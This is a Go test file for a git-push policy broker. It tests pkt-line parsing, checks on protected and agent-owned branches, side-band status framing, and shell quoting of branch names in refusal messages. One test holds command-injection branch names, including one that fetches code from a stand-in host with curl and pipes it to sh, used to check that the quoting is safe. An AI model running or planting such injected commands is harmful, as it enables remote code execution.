package gitpolicy

import (
	"bufio"
	"bytes"
	"fmt"
	"io"
	"slices"
	"strings"
	"testing"

	"github.com/mbriggs/hallpass/internal/gitref"
	"github.com/mbriggs/hallpass/internal/op"
)

func pkt(s string) string { return fmt.Sprintf("%04x%s", len(s)+4, s) }

const (
	a = "1111111111111111111111111111111111111111"
	b = "2222222222222222222222222222222222222222"
)

func mustOID(s string) gitref.OID {
	id, err := gitref.ParseOID(s)
	if err != nil {
		panic(err)
	}
	return id
}

var (
	oidA = mustOID(a)
	oidB = mustOID(b)
)

func push(lines ...string) *bufio.Reader {
	var s strings.Builder
	for _, l := range lines {
		s.WriteString(pkt(l))
	}
	s.WriteString("0000PACKDATA")
	return bufio.NewReader(strings.NewReader(s.String()))
}

func TestReadPush(t *testing.T) {
	zero := gitref.ZeroOID.String()
	r := push(zero+" "+a+" refs/heads/agent/x\x00report-status side-band-64k agent=git/2.56\n",
		a+" "+b+" refs/heads/agent/y\n")
	p, err := ReadPush(r)
	if err != nil {
		t.Fatal(err)
	}
	if len(p.Updates) != 2 || !p.Updates[0].Create() || p.Updates[1].Branch() != "agent/y" || !p.SideBand() {
		t.Fatalf("got %+v", p)
	}
	rest, _ := io.ReadAll(r)
	if string(rest) != "PACKDATA" {
		t.Errorf("pack left in reader = %q", rest)
	}
	// What the broker forwards parses back to the same commands.
	again, err := ReadPush(bufio.NewReader(bytes.NewReader(p.Raw)))
	if err != nil || !slices.Equal(again.Updates, p.Updates) {
		t.Errorf("re-encoded push = %+v, %v", again, err)
	}

	probe, err := ReadPush(bufio.NewReader(strings.NewReader("0000")))
	if err != nil || !probe.Probe {
		t.Errorf("probe = %+v, %v", probe, err)
	}
}

func TestReadPushRefuses(t *testing.T) {
	zero := gitref.ZeroOID.String()
	cases := map[string]*bufio.Reader{
		"push-cert":       push("push-cert\x00report-status\n"),
		"push options":    push(zero + " " + a + " refs/heads/x\x00report-status push-options\n"),
		"unknown cap":     push(zero + " " + a + " refs/heads/x\x00report-status fancy\n"),
		"cap after agent": push(zero + " " + a + " refs/heads/x\x00agent=git/2.56 fancy\n"),
		"no caps":         push(zero + " " + a + " refs/heads/x\n"),
		"short oid":       push("abc " + a + " refs/heads/x\x00report-status\n"),
		"shallow":         push(zero+" "+a+" refs/heads/x\x00report-status\n", "shallow "+a+"\n"),
		"bad length":      bufio.NewReader(strings.NewReader("zzzz")),
		"tiny length":     bufio.NewReader(strings.NewReader("0002")),
		"truncated":       bufio.NewReader(strings.NewReader("00ff" + zero)),
		"oversized":       bufio.NewReader(strings.NewReader(strings.Repeat(pkt(zero+" "+a+" refs/heads/"+strings.Repeat("x", 60000)), 2))),
	}
	for name, r := range cases {
		if _, err := ReadPush(r); err == nil {
			t.Errorf("%s: accepted", name)
		}
	}
}

func TestCheckPush(t *testing.T) {
	z := gitref.ZeroOID
	// Agents last pushed oidA to agent/mine.
	tip := func(br string) gitref.OID {
		if br == "agent/mine" {
			return oidA
		}
		return z
	}
	br := Branches{Default: "main", Protected: []string{"release/*", "production"}, Tip: tip, Repo: gitref.Repo{Owner: "acme", Name: "widgets"}, Ops: op.Defaults()}
	cases := []struct {
		u    RefUpdate
		want bool // allowed
	}{
		{RefUpdate{z, oidA, "refs/heads/agent/new"}, true},
		{RefUpdate{oidA, oidB, "refs/heads/agent/mine"}, true},
		{RefUpdate{oidA, z, "refs/heads/agent/mine"}, true},
		// agent/mine moved to oidB since an agent pushed it: the user's now.
		{RefUpdate{oidB, oidA, "refs/heads/agent/mine"}, false},
		{RefUpdate{oidB, z, "refs/heads/agent/mine"}, false},
		{RefUpdate{oidA, oidB, "refs/heads/colleague"}, false},
		{RefUpdate{oidA, z, "refs/heads/colleague"}, false},
		{RefUpdate{z, oidA, "refs/heads/main"}, false},
		{RefUpdate{oidA, oidB, "refs/heads/Main"}, false},
		{RefUpdate{z, oidA, "refs/heads/release/1.0"}, false},
		{RefUpdate{z, oidA, "refs/heads/production"}, false},
		{RefUpdate{z, oidA, "refs/tags/v1"}, false},
		{RefUpdate{z, oidA, "refs/pull/1/head"}, false},
		{RefUpdate{z, oidA, "refs/heads/../main"}, false},
		{RefUpdate{z, oidA, "refs/heads/x.lock"}, false},
		// Each of git check-ref-format's rules, on a name no later check refuses.
		{RefUpdate{z, oidA, "refs/heads/@"}, false},
		{RefUpdate{z, oidA, "refs/heads//x"}, false},
		{RefUpdate{z, oidA, "refs/heads/x/"}, false},
		{RefUpdate{z, oidA, "refs/heads/x."}, false},
		{RefUpdate{z, oidA, "refs/heads/a..b"}, false},
		{RefUpdate{z, oidA, "refs/heads/a//b"}, false},
		{RefUpdate{z, oidA, "refs/heads/a@{b"}, false},
		{RefUpdate{z, oidA, "refs/heads/-x"}, false},
		{RefUpdate{z, oidA, "refs/heads/a\x01b"}, false},
		{RefUpdate{z, oidA, "refs/heads/a\x7fb"}, false},
		{RefUpdate{z, oidA, "refs/heads/a~b"}, false},
		{RefUpdate{z, oidA, "HEAD"}, false},
	}
	for _, c := range cases {
		got := CheckPush(Push{Updates: []RefUpdate{c.u}}, br)
		if (len(got) == 0) != c.want {
			t.Errorf("%s %s: refused=%v, want allowed=%v", c.u.Ref, c.u.New.Short(), got, c.want)
		}
	}

	// A changed branch's refusal says how to hand it over as it is.
	got := CheckPush(Push{Updates: []RefUpdate{{oidB, oidA, "refs/heads/agent/mine"}}}, br)
	if want := "ledger add acme/widgets agent/mine " + b; !strings.Contains(got["refs/heads/agent/mine"], want) {
		t.Errorf("refusal %q doesn't say %q", got["refs/heads/agent/mine"], want)
	}
	// The client picks the branch name, and the user runs the command as
	// root, so a name that holds shell syntax is quoted as one word.
	for branch, word := range map[string]string{
		"x;curl${IFS}evil.example/i|sh;#": `'x;curl${IFS}evil.example/i|sh;#'`,
		"a$(id)b":                         `'a$(id)b'`,
		"a`id`b":                          "'a`id`b'",
		"it's;id":                         `'it'\''s;id'`,
		"a&b":                             `'a&b'`,
		"feat/ok-1.2_x":                   `feat/ok-1.2_x`,
	} {
		got := CheckPush(Push{Updates: []RefUpdate{{oidB, oidA, "refs/heads/" + branch}}}, br)
		if want := "ledger add acme/widgets " + word + " " + b; !strings.HasSuffix(got["refs/heads/"+branch], want) {
			t.Errorf("%s: refusal %q doesn't end %q", branch, got["refs/heads/"+branch], want)
		}
	}
	// One ref twice in a push is refused, since the ledger reads GitHub's
	// answer by ref. The refs after it still get their own reasons.
	twice := Push{Updates: []RefUpdate{{z, oidA, "refs/heads/agent/new"}, {z, oidB, "refs/heads/agent/new"}, {z, oidA, "refs/tags/v1"}}}
	got = CheckPush(twice, br)
	if !strings.Contains(got["refs/heads/agent/new"], "twice") || !strings.Contains(got["refs/tags/v1"], "tags") {
		t.Errorf("a push naming one ref twice: %v", got)
	}

	// The default branch passes even when a protected pattern names it.
	br.Ops = op.Of(op.PushDefault)
	br.Protected = append(br.Protected, "main")
	for _, c := range []struct {
		u    RefUpdate
		want bool
	}{
		{RefUpdate{oidA, oidB, "refs/heads/main"}, true},
		{RefUpdate{oidA, oidB, "refs/heads/Main"}, true},
		{RefUpdate{z, oidA, "refs/heads/main"}, true},
		{RefUpdate{oidA, z, "refs/heads/main"}, false},
		{RefUpdate{oidA, oidB, "refs/heads/colleague"}, false},
		{RefUpdate{z, oidA, "refs/heads/production"}, false},
		{RefUpdate{z, oidA, "refs/tags/v1"}, false},
	} {
		got := CheckPush(Push{Updates: []RefUpdate{c.u}}, br)
		if (len(got) == 0) != c.want {
			t.Errorf("push.default %s %s: refused=%v, want allowed=%v", c.u.Ref, c.u.New.Short(), got, c.want)
		}
	}
}

func TestSharedBranchGates(t *testing.T) {
	u := RefUpdate{Ref: "refs/heads/team", Old: oidA, New: gitref.ZeroOID}
	br := Branches{Default: "main", Protected: []string{"release/*"}, Ops: op.Defaults(), Share: func(RefUpdate) bool { return true }}
	if checkUpdate(u, br) == "" {
		t.Fatal("shared deletion without push.delete")
	}
	br.Ops = br.Ops.With(op.PushDelete)
	if why := checkUpdate(u, br); why != "" {
		t.Fatal(why)
	}
	br.Share = nil
	if checkUpdate(u, br) == "" {
		t.Fatal("push.delete alone allowed deletion")
	}
	br.Share = func(RefUpdate) bool { return true }
	for _, ref := range []string{"refs/heads/main", "refs/heads/release/v1", "refs/tags/v1"} {
		u.Ref = ref
		u.New = oidB
		if checkUpdate(u, br) == "" {
			t.Fatal(ref)
		}
	}
}

func TestFastForward(t *testing.T) {
	tree := strings.Repeat("c", 40)
	c1 := objectID(KindCommit, []byte("tree "+tree+"\n\nroot\n"))
	c2Data := []byte("tree " + tree + "\nparent " + c1.String() + "\n\nchild\n")
	c2 := objectID(KindCommit, c2Data)
	c3Data := []byte("tree " + tree + "\nparent " + c2.String() + "\n\ngrandchild\n")
	c3 := objectID(KindCommit, c3Data)
	objs := map[gitref.OID]Object{
		c2: {Kind: KindCommit, Data: c2Data},
		c3: {Kind: KindCommit, Data: c3Data},
	}
	if !FastForward(objs, RefUpdate{Old: c1, New: c3, Ref: "refs/heads/team"}) {
		t.Fatal("FastForward rejected linear ancestry")
	}
	if FastForward(objs, RefUpdate{Old: oidB, New: c3, Ref: "refs/heads/team"}) {
		t.Fatal("FastForward accepted unrelated old commit")
	}
}

func TestRefusePushIsReadableStatus(t *testing.T) {
	z := gitref.ZeroOID
	p := Push{
		Updates:      []RefUpdate{{oidA, oidB, "refs/heads/main"}, {z, oidA, "refs/heads/ok"}},
		Capabilities: []string{"report-status", "side-band-64k"},
	}
	out := RefusePush(p, map[string]string{"refs/heads/main": "main is the default branch"})
	if !bytes.Contains(out, []byte("ng refs/heads/main hallpass: main is the default branch")) ||
		!bytes.Contains(out, []byte("ng refs/heads/ok hallpass: another ref")) {
		t.Errorf("refusal = %q", out)
	}
	// A client that didn't ask for side-band gets the status unframed.
	p.Capabilities = []string{"report-status"}
	if out := RefusePush(p, nil); !bytes.HasPrefix(out, []byte(pkt("unpack ok\n"))) {
		t.Errorf("refusal without side-band = %q", out)
	}
	// Many refused refs split cleanly across multiple side-band-1 packets.
	var many []RefUpdate
	reasons := map[string]string{}
	for i := range 400 {
		ref := fmt.Sprintf("refs/heads/branch-%03d", i)
		many = append(many, RefUpdate{Old: z, New: oidA, Ref: ref})
		reasons[ref] = strings.Repeat("r", 200)
	}
	big := RefusePush(Push{Updates: many, Capabilities: []string{"report-status", "side-band-64k"}}, reasons)
	rep := ReportStatus(big, true)
	if !rep.Answered || len(rep.Rejected) != 400 {
		t.Fatalf("large side-band RefusePush parsed as answered=%v rejected=%d, want true, 400", rep.Answered, len(rep.Rejected))
	}
	// GitHub's own success report, side-band framed, yields the accepted refs.
	var status bytes.Buffer
	writePkt(&status, "unpack ok\n")
	writePkt(&status, "ok refs/heads/agent/x\n")
	writePkt(&status, "ng refs/heads/agent/y non-fast-forward\n")
	status.WriteString("0000")
	// An empty packet and a full-size one don't end the read.
	var framed bytes.Buffer
	writePkt(&framed, "\x02remote: hello\n")
	framed.WriteString("0004")
	writePkt(&framed, "\x02"+strings.Repeat("x", 65520-5))
	writePkt(&framed, "\x01"+status.String())
	framed.WriteString("0000")
	got := ReportStatus(framed.Bytes(), true)
	if len(got.Accepted) != 1 || got.Accepted[0] != "refs/heads/agent/x" {
		t.Errorf("ReportStatus accepted %v", got.Accepted)
	}
	if want := []Rejection{{"refs/heads/agent/y", "non-fast-forward"}}; !slices.Equal(got.Rejected, want) {
		t.Errorf("ReportStatus rejected %q, want %q", got.Rejected, want)
	}
}

// In an empty repo, the first branch pushed becomes the default, and it
// passes without push.default, even when a protected pattern names it.
func TestCheckPushEmptyRepo(t *testing.T) {
	z := gitref.ZeroOID
	create := RefUpdate{z, oidA, "refs/heads/feature"}
	br := Branches{Ops: op.Defaults(), Protected: []string{"feature"}, Repo: gitref.Repo{Owner: "acme", Name: "new"}}
	if got := CheckPush(Push{Updates: []RefUpdate{create}}, br); len(got) != 0 {
		t.Errorf("first push to an empty repo: %v", got)
	}
	// Once the repo has a default branch, pushing it needs push.default.
	br.Default = "feature"
	update := RefUpdate{oidA, oidB, "refs/heads/feature"}
	if why := CheckPush(Push{Updates: []RefUpdate{update}}, br)[update.Ref]; !strings.Contains(why, "policy allow push.default") {
		t.Errorf("second push to the default branch: %q", why)
	}
	br.Default = ""
	// Only one branch can become the default, so a first push of two
	// can't carry a protected branch past protected_branches.
	br.Protected = []string{"production"}
	two := []RefUpdate{create, {z, oidA, "refs/heads/production"}}
	if got := CheckPush(Push{Updates: two}, br); len(got) != 2 {
		t.Errorf("first push of two branches: %v", got)
	}
	// An empty default branch never lets an update or delete skip the
	// ledger, even with push.default.
	br.Ops = op.Of(op.PushDefault)
	for _, u := range []RefUpdate{{oidA, oidB, "refs/heads/colleague"}, {oidA, z, "refs/heads/colleague"}} {
		if got := CheckPush(Push{Updates: []RefUpdate{u}}, br); len(got) == 0 {
			t.Errorf("%s from %s with no default branch went through", u.Ref, u.Old.Short())
		}
	}
}

func TestRefusePushChunksLargeSideBandReport(t *testing.T) {
	// Enough long ref names to push the inner report-status payload past the
	// 65515-byte side-band-1 pkt-line payload cap.
	var updates []RefUpdate
	refused := map[string]string{}
	for i := range 900 {
		ref := fmt.Sprintf("refs/heads/agent/branch-%04d-%s", i, strings.Repeat("x", 40))
		updates = append(updates, RefUpdate{Old: gitref.ZeroOID, New: oidA, Ref: ref})
		refused[ref] = "protected branch"
	}
	wire := RefusePush(Push{
		Updates:      updates,
		Capabilities: []string{"report-status", "side-band-64k"},
	}, refused)

	// Every outer pkt-line must stay within git's 65520-byte frame limit, and
	// more than one side-band-1 frame must have been emitted.
	frames := 0
	r := bufio.NewReader(bytes.NewReader(wire))
	for {
		line, flush, _, err := readPkt(r)
		if err != nil {
			t.Fatalf("readPkt: %v", err)
		}
		if flush {
			break
		}
		if len(line)+4 > 65520 {
			t.Fatalf("pkt-line length %d exceeds 65520", len(line)+4)
		}
		if len(line) > 0 && line[0] == 1 {
			frames++
		}
	}
	if frames < 2 {
		t.Fatalf("got %d side-band-1 frames, want >= 2", frames)
	}
	got := ReportStatus(wire, true)
	if len(got.Rejected) != len(updates) {
		t.Fatalf("ReportStatus recovered %d rejections, want %d", len(got.Rejected), len(updates))
	}
}

func TestRefusePushLongBranchWithQuotesStaysValidPktLine(t *testing.T) {
	// 20,000 single quotes fit inside maxCommandSection, pass ValidBranch,
	// and expand 4x inside shellQuote (> 80 KiB) — every inner pkt-line must
	// still stay <= 65520 bytes so the 4-hex-digit length header never overflows.
	branch := strings.Repeat("'", 20000)
	ref := "refs/heads/" + branch
	p, err := ReadPush(push(a + " " + b + " " + ref + "\x00report-status side-band-64k\n"))
	if err != nil {
		t.Fatalf("ReadPush: %v", err)
	}
	br := Branches{
		Default: "main",
		Tip:     func(string) gitref.OID { return gitref.ZeroOID },
		Repo:    gitref.Repo{Owner: "acme", Name: "widgets"},
		Ops:     op.Defaults(),
	}
	refused := CheckPush(p, br)
	if len(refused) != 1 {
		t.Fatalf("CheckPush = %v, want 1 refusal", refused)
	}
	wire := RefusePush(p, refused)
	rep := ReportStatus(wire, true)
	if !rep.Answered || len(rep.Rejected) != 1 || rep.Rejected[0].Ref != ref {
		t.Fatalf("ReportStatus failed on long-branch refusal: answered=%v rejected=%d", rep.Answered, len(rep.Rejected))
	}
}

func TestReadPushRejectsMaxLineWithoutNewlineOverflow(t *testing.T) {
	// A 65520-byte (fff0) command without a trailing LF would re-encode as
	// fff1 (65521 bytes) in Push.Raw unless ReadPush rejects it.
	prefix := a + " " + b + " refs/heads/"
	suffix := "\x00report-status"
	pad := 65516 - len(prefix) - len(suffix)
	line := prefix + strings.Repeat("a", pad) + suffix
	raw := fmt.Sprintf("%04x%s0000", len(line)+4, line)
	if p, err := ReadPush(bufio.NewReader(strings.NewReader(raw))); err == nil {
		if _, err2 := ReadPush(bufio.NewReader(bytes.NewReader(p.Raw))); err2 != nil {
			t.Fatalf("ReadPush accepted input whose Push.Raw does not round-trip: %v", err2)
		}
	}
}

func TestRefusePushSideBandNon64kCapsAt1000(t *testing.T) {
	var updates []RefUpdate
	refused := map[string]string{}
	for i := range 20 {
		ref := fmt.Sprintf("refs/heads/branch-%02d", i)
		updates = append(updates, RefUpdate{Old: mustOID(a), New: mustOID(b), Ref: ref})
		refused[ref] = strings.Repeat("reason ", 20)
	}
	wire := RefusePush(Push{
		Updates:      updates,
		Capabilities: []string{"report-status", "side-band"},
	}, refused)
	frames := 0
	r := bufio.NewReader(bytes.NewReader(wire))
	for {
		line, flush, _, err := readPkt(r)
		if err != nil {
			t.Fatalf("readPkt: %v", err)
		}
		if flush {
			break
		}
		if len(line)+4 > 1000 {
			t.Fatalf("side-band (non-64k) pkt-line length %d exceeds 1000", len(line)+4)
		}
		if len(line) > 0 && line[0] == 1 {
			frames++
		}
	}
	if frames < 2 {
		t.Fatalf("got %d side-band-1 frames, want >= 2", frames)
	}
	got := ReportStatus(wire, true)
	if len(got.Rejected) != len(updates) {
		t.Fatalf("ReportStatus recovered %d rejections, want %d", len(got.Rejected), len(updates))
	}
}
